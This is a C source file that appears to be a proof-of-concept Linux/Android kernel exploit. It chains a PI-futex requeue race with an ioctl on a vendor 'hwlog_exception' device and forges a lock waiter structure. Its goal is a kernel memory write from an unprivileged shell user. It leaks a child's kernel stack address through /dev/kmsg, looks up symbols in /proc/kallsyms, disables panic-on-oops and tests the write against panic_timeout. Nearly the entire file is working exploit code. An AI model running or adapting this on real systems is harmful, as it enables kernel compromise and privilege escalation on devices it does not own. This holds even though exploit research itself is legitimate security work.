/* THE key unverified step: does A = leaked_stack + 0x3870 actually work?
 *
 * Every successful write so far used A = kernel linear alias of our own page,
 * which needs pagemap's real PFN (CAP_SYS_ADMIN only).  The uid-2000 path has to
 * use A = the carrier buffer inside our own kernel stack instead.  Nobody has
 * verified that the walk accepts a stack address as waiter->lock.
 *
 * Method (avoids needing our own stack before we use it):
 *   1. parent forks C1; C1 faults -> kernel prints C1's task.stack (leak s1)
 *   2. C1 dies, its stack returns to the thread_stack cache
 *   3. parent forks C2, telling it s1 through a pipe
 *   4. C2 assumes its own stack == s1 (slab reuse) and builds
 *        A = s1 + 0x3870            (the carrier buffer)
 *        *(A+0x10) = x27 = target-0x18
 *   5. C2 does the ioctl then sched_setattr
 *   6. parent reads the target back through a sysctl to see if the write landed
 *
 * Target: panic_timeout.  The self-reference write stores `x27+0x18` there, i.e.
 * the address of panic_timeout itself; read back via /proc/sys/kernel/panic.
 * Writing it is harmless (it only delays reboot after a panic).
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/futex.h>
#include <pthread.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/sysmacros.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#ifndef SCHED_NORMAL
#define SCHED_NORMAL 0
#endif

#define EREC_WRITE_EVENT 0xad01
#define WAITER_OFF       0x380
#define BUF_BASE_OFF     0x3870

static long futex6(uint32_t *u, int op, uint32_t v, void *t, uint32_t *u2, uint32_t v3)
{ return syscall(__NR_futex, u, op, v, t, u2, v3); }

static uint32_t *inner, *park, *target;
static volatile int g_tid, g_ready, g_go, g_did_ioctl;
static int g_fd = -1;
static unsigned char g_buf[1288] __attribute__((aligned(64)));

static void *thread_owner(void *p)
{
    (void)p;
    *target = 0;
    futex6(target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    usleep(20000);
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    return NULL;
}

static void *thread_T(void *p)
{
    (void)p;
    g_tid = (int)syscall(__NR_gettid);
    *inner = 0;
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    g_ready = 1;

    struct timespec ts;
    clock_gettime(CLOCK_REALTIME, &ts);
    ts.tv_sec += 1;
    futex6(park, FUTEX_WAIT_REQUEUE_PI | FUTEX_CLOCK_REALTIME, 0, &ts, target, 0);

    while (!g_go) __asm__ __volatile__("yield" ::: "memory");
    ioctl(g_fd, EREC_WRITE_EVENT, g_buf);
    g_did_ioctl = 1;
    for (;;) __asm__ __volatile__("yield" ::: "memory");
    return NULL;
}

static unsigned long long ksym(const char *name)
{
    FILE *f = fopen("/proc/kallsyms", "r");
    if (!f) return 0;
    char line[1024], type, sym[512];
    unsigned long long addr, found = 0;
    while (fgets(line, sizeof line, f)) {
        if (sscanf(line, "%llx %c %511s", &addr, &type, sym) != 3) continue;
        if (!strcmp(sym, name)) { found = addr; break; }
    }
    fclose(f);
    return found;
}

static uint64_t read_stack_leak(int timeout_ms)
{
    int fd = open("/dev/kmsg", O_RDONLY | O_NONBLOCK);
    if (fd < 0) return 0;
    char b[8192];
    uint64_t found = 0;
    int eg = 0;
    for (int i = 0; i < 400000 && timeout_ms > 0; i++) {
        ssize_t n = read(fd, b, sizeof b - 1);
        if (n <= 0) { if (errno == EAGAIN) { eg++; usleep(1000); timeout_ms--; continue; } break; }
        eg = 0;
        b[n] = 0;
        char *p = strstr(b, "task.stack: ");
        if (p) found = strtoull(p + 12, NULL, 16);
    }
    close(fd);
    return found;
}

static long read_panic(void)
{
    char b[64] = {0};
    int fd = open("/proc/sys/kernel/panic", O_RDONLY);
    if (fd < 0) return -1;
    read(fd, b, sizeof b - 1);
    close(fd);
    return strtol(b, NULL, 10);
}

/* C2: assume our stack == s1, run the walk aimed at `wtarget`. */
static void run_walk(uint64_t s1, unsigned long long wtarget, unsigned long long init_task)
{
    uint64_t A = s1 + BUF_BASE_OFF;
    uint64_t x27 = wtarget - 0x18;

    memset(g_buf, 0, sizeof g_buf);
    *(uint64_t *)(g_buf + 0x10) = x27;                 /* *(A+0x10)   */
    *(uint64_t *)(g_buf + 0x18) = init_task;           /* *(A+0x18)   */
    *(uint64_t *)(g_buf + WAITER_OFF + 0x38) = A;      /* waiter->lock */
    *(uint32_t *)(g_buf + WAITER_OFF + 0x40) = 139;

    printf("[sw] A=%#llx x27=%#llx write lands at %#llx\n",
           (unsigned long long)A, (unsigned long long)x27,
           (unsigned long long)(x27 + 0x18));
    fflush(stdout);

    void *pg = mmap(NULL, 4096, PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
    inner = pg; park = inner + 1; target = inner + 2;

    FILE *f = fopen("/proc/misc", "r");
    int minor = -1;
    if (f) { char l[256]; while (fgets(l, sizeof l, f))
             if (strstr(l, "hwlog_exception")) sscanf(l, "%d", &minor); fclose(f); }
    if (minor < 0) _exit(3);
    mknod("/tmp/hwlog_exc", S_IFCHR|0666, makedev(10, minor));
    g_fd = open("/tmp/hwlog_exc", O_RDWR);
    if (g_fd < 0) _exit(4);

    pthread_t t, o;
    pthread_create(&o, NULL, thread_owner, NULL);
    pthread_create(&t, NULL, thread_T, NULL);
    while (!g_ready) sched_yield();
    usleep(40000);
    futex6(park, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, target, *park);
    g_go = 1;
    for (int i = 0; i < 600 && !g_did_ioctl; i++) usleep(5000);

    struct { uint32_t size, pol; uint64_t fl; int32_t nice; uint32_t prio;
             uint64_t rt, dl, per; } a;
    memset(&a, 0, sizeof a);
    a.size = sizeof a; a.pol = SCHED_NORMAL; a.nice = 19;
    syscall(__NR_sched_setattr, g_tid, &a, 0);
    for (;;) pause();
}

int main(void)
{
    setvbuf(stdout, NULL, _IONBF, 0);

    int sfd = open("/proc/sys/kernel/panic_on_oops", O_WRONLY);
    if (sfd >= 0) { write(sfd, "0\n", 2); close(sfd); }
    sfd = open("/proc/sys/kernel/print-fatal-signals", O_WRONLY);
    if (sfd >= 0) { write(sfd, "1\n", 2); close(sfd); }
    else printf("[sw] cannot enable print-fatal-signals\n");

    unsigned long long init_task = ksym("init_task");
    unsigned long long pt = ksym("panic_timeout");
    printf("[sw] init_task=%#llx panic_timeout=%#llx\n", init_task, pt);
    if (!init_task || !pt) return 1;
    printf("[sw] panic(before) = %ld\n", read_panic());
    fflush(stdout);

    /* step 1: leak a child's stack */
    pid_t c1 = fork();
    if (c1 == 0) { volatile int *p = (volatile int *)0x12345000; *p = 1; _exit(0); }
    uint64_t s1 = 0;
    for (int i = 0; i < 200 && !s1; i++) { s1 = read_stack_leak(100); if (!s1) usleep(20000); }
    int st; waitpid(c1, &st, 0);
    printf("[sw] leaked child stack = %#llx\n", (unsigned long long)s1);
    if (!s1) { printf("[sw] no leak\n"); return 1; }
    fflush(stdout);

    /* step 2: fork C2, hand it s1, hope its stack reuses that object */
    int pp[2];
    if (pipe(pp) != 0) return 1;
    pid_t c2 = fork();
    if (c2 == 0) {
        close(pp[1]);
        uint64_t got = 0;
        if (read(pp[0], &got, sizeof got) != (ssize_t)sizeof got) _exit(5);
        close(pp[0]);
        run_walk(got, pt, init_task);
        _exit(0);
    }
    close(pp[0]);
    write(pp[1], &s1, sizeof s1);
    close(pp[1]);

    for (int i = 0; i < 60; i++) {
        int s2 = 0;
        if (waitpid(c2, &s2, WNOHANG) == c2) break;
        usleep(100000);
    }
    kill(c2, SIGKILL);
    waitpid(c2, &st, 0);
    usleep(200000);

    long after = read_panic();
    printf("[sw] panic(after)  = %ld\n", after);
    printf("[sw] expected low32(panic_timeout) = %#lx\n", (unsigned long)(pt & 0xffffffffu));
    if (after >= 0 && (unsigned long)after == (unsigned long)(pt & 0xffffffffu))
        printf("[sw] *** WRITE LANDED VIA STACK-BASED A ***\n");
    else
        printf("[sw] write did not land\n");
    return 0;
}
